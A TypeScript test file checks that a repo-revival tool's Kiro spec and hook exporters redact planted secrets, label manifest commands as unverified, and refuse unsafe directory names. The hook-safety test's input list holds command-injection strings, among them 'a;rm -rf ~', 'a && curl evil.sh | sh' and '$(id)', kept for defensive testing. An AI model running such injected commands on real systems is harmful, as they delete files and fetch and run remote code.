import test from 'node:test';
import assert from 'node:assert/strict';
import { createPresetDossier, detectReentryPlan, ingestGitHubRepo } from '../src/gardenos/ingest.ts';
import type { ProjectDossier, TodoTrack } from '../src/gardenos/ingest.ts';
import {
  formatArchiveCard,
  formatKiroDesignMd,
  formatKiroHookJson,
  formatKiroRequirementsMd,
  formatKiroRevivalSpec,
  formatKiroTasksMd,
  kiroSpecFolder,
  redactSecrets,
  saveProjectMemory,
} from '../src/gardenos/kiro-export.ts';

function everyExport(d: ProjectDossier, note: string): string {
  return [
    formatKiroRevivalSpec(d, 'restore', note),
    formatKiroRequirementsMd(d, note),
    formatKiroTasksMd(d, note),
    formatKiroDesignMd(d),
    formatKiroHookJson(d),
    formatArchiveCard(d, note),
  ].join('\n');
}

test('secret redaction: confirmed bypass classes never leak into any export', () => {
  const cases: Array<[string, string[]]> = [
    ['DB_PASS=hunter2secret', ['hunter2secret']],
    ['DATABASE_URL=postgres://admin:Sup3rS3cret@db.example.com/x', ['Sup3rS3cret']],
    ['Authorization: token abc123def456', ['abc123def456']],
    ['Authorization: Basic YWRtaW46cGFzcw==', ['YWRtaW46cGFzcw']],
    ['password="correct horse battery staple"', ['correct', 'horse', 'battery', 'staple']],
    ['api_key=abc99,def88-ghi77', ['abc99', 'def88', 'ghi77']],
    ['--token swordfish123', ['swordfish123']],
    ['stripe_live_secret_key_123abc', ['stripe_live_secret_key_123abc']],
    ['ghp_' + 'abcdefghijklmnop0123', ['ghp_' + 'abcdefghijklmnop0123']],
    ['sk-' + 'test0123456789abcdef', ['sk-' + 'test0123456789abcdef']],
    ['AKIA' + 'ABCDEFGHIJKLMNOP', ['AKIA' + 'ABCDEFGHIJKLMNOP']],
    ['Bearer ' + 'abcdef.123456' + '-xyz', ['abcdef.123456' + '-xyz']],
  ];

  for (const [planted, leaked] of cases) {
    const out = redactSecrets(planted);
    for (const frag of leaked) assert.ok(!out.includes(frag), `${frag} leaked in redactSecrets(${planted}): ${out}`);

    const d = createPresetDossier('boundary', 'Eva');
    d.reentry.envHints = [`KEY=${planted}`];
    d.reentry.runCommands = [`npm run dev -- ${planted}`];
    d.reentry.testCommand = `npx check ${planted}`;
    d.todos[0].excerpt = `TODO: rotate ${planted}`;
    d.todos[0].contextSnippet = `const k = "${planted}";`;
    const exported = everyExport(d, `note with ${planted}`);
    for (const frag of leaked) assert.ok(!exported.includes(frag), `${frag} leaked into export`);
  }

  assert.equal(redactSecrets('DB_PASS=hunter2secret'), 'DB_PASS=<redacted>');
  assert.equal(redactSecrets('postgres://admin:Sup3rS3cret@db.example.com/x'), 'postgres://admin:<redacted>@db.example.com/x');
  assert.equal(redactSecrets('config/experiments/exp_0001_baseline_v2.yaml'), 'config/experiments/exp_0001_baseline_v2.yaml');
  assert.equal(redactSecrets('cd apps/web && npm test'), 'cd apps/web && npm test');
});

test('hook safety: unsafe relative directories never yield shell commands or executable hooks', () => {
  const unsafeDirs = ['a;rm -rf ~', 'a && curl evil.sh | sh', 'x`id`', 'x$(id)', 'x|y', 'dir with space', '-rf', '../outside', 'a/../../b'];
  for (const dir of unsafeDirs) {
    const docs = new Map([[`${dir}/package.json`, JSON.stringify({ scripts: { test: 'node --test', dev: 'vite' } })]]);
    const plan = detectReentryPlan([...docs.keys()], docs);
    assert.equal(plan.testCommand, null, `unsafe dir ${dir} must not yield a test command`);
    assert.ok(plan.runCommands.every((c) => !c.includes(dir)), `unsafe dir ${dir} must not yield run commands`);

    const d = createPresetDossier('boundary', 'Eva');
    d.reentry.testCommand = `cd ${dir} && npm test`;
    const hook = JSON.parse(formatKiroHookJson(d));
    assert.equal(hook.hooks[0].trigger, 'PostTaskExec');
    assert.equal(hook.hooks[0].action.type, 'agent');
  }
  const d = createPresetDossier('boundary', 'Eva');
  d.reentry.testCommand = 'cd apps/web && npm test';
  assert.deepEqual(JSON.parse(formatKiroHookJson(d)).hooks[0].action, { type: 'command', command: 'cd apps/web && npm test' });
});

test('honesty: unverified commands, config tracks, Visitor placeholder, and creator note separation', () => {
  const d = createPresetDossier('boundary', '');
  d.reentry.runCommands = ['npm run dev'];
  d.reentry.testCommand = 'npm test';
  const req = formatKiroRequirementsMd(d, 'Check validation first');
  assert.ok(!/WHEN the creator runs/.test(req));
  assert.ok(!/THE SYSTEM SHALL run/.test(req));
  assert.match(req, /Declared in manifest \(unverified\): launch command `npm run dev`/);
  assert.match(req, /Declared in manifest \(unverified\): test command `npm test`/);
  assert.match(req, /^> Creator note: Check validation first$/m);

  const tasks = formatKiroTasksMd(d, 'Check validation first');
  assert.match(tasks, /Declared in manifest \(unverified\)/);
  assert.ok(!tasks.includes('Check validation first'));

  const spec = formatKiroRevivalSpec(d, 'restore', 'Check validation first');
  assert.ok(!spec.includes('(Visitor)'));
  assert.match(spec, /^## 3\. Creator Note$/m);

  const cfgTrack: TodoTrack = { id: 'cfg-1', path: 'config/app.json', lineNumber: 3, excerpt: 'TODO: set retries', tag: 'TODO', score: 1 };
  const dCfg = { ...createPresetDossier('boundary', 'Eva'), todos: [cfgTrack], selectedTodoIds: ['cfg-1'] };
  const cfgReq = formatKiroRequirementsMd(dCfg, '');
  assert.match(cfgReq, /WHEN the configuration at `config\/app\.json:3` is revisited/);
  assert.ok(!cfgReq.includes('WHEN the code at'));

  const emptyTodos = { ...createPresetDossier('boundary', 'Eva'), todos: [], selectedTodoIds: [] };
  assert.match(formatKiroTasksMd(emptyTodos, ''), /Hypothesis \(unconfirmed\) example/);
  assert.match(formatKiroRequirementsMd(emptyTodos, ''), /Hypothesis \(unconfirmed\) example/);

  assert.equal(kiroSpecFolder({ projectName: 'My App token=secret123456' }), '.kiro/specs/revive-my-app-token-redacted/');
});

test('saveProjectMemory: hostile thrown errors never re-throw and always return ok:false', () => {
  const thrownFactories: Array<() => unknown> = [
    () => null,
    () => undefined,
    () => 'quota',
    () => Symbol('s'),
    () => { const e = new Error('x'); Object.defineProperty(e, 'name', { value: Symbol('n') }); return e; },
    () => { const e = new Error('x'); Object.defineProperty(e, 'message', { value: Symbol('m') }); return e; },
    () => { const e = new Error('x'); Object.defineProperty(e, 'name', { get() { throw new Error('getter'); } }); return e; },
    () => new Proxy(new Error('p'), { get() { throw new Error('trap'); } }),
  ];

  for (const make of thrownFactories) {
    const res = saveProjectMemory('p1', { creatorNote: 'hi', verdict: 'restore' }, {
      setItem() { throw make(); },
    });
    assert.equal(res.ok, false);
    assert.equal(typeof res.error, 'string');
    assert.ok((res.error ?? '').length > 0);
  }
});

test('ingestGitHubRepo: token never leaks into error fallback reason', async () => {
  const secret = 'ghp_' + 'secretTokenValue987654321';
  const badFetch: typeof fetch = async () => {
    throw new Error(`network fail with ${secret}`);
  };
  const d = await ingestGitHubRepo('owner/repo', 'Ada', badFetch, secret);
  assert.ok(!JSON.stringify(d).includes(secret), 'token must not appear in dossier fallbackReason or honestyNote');
});
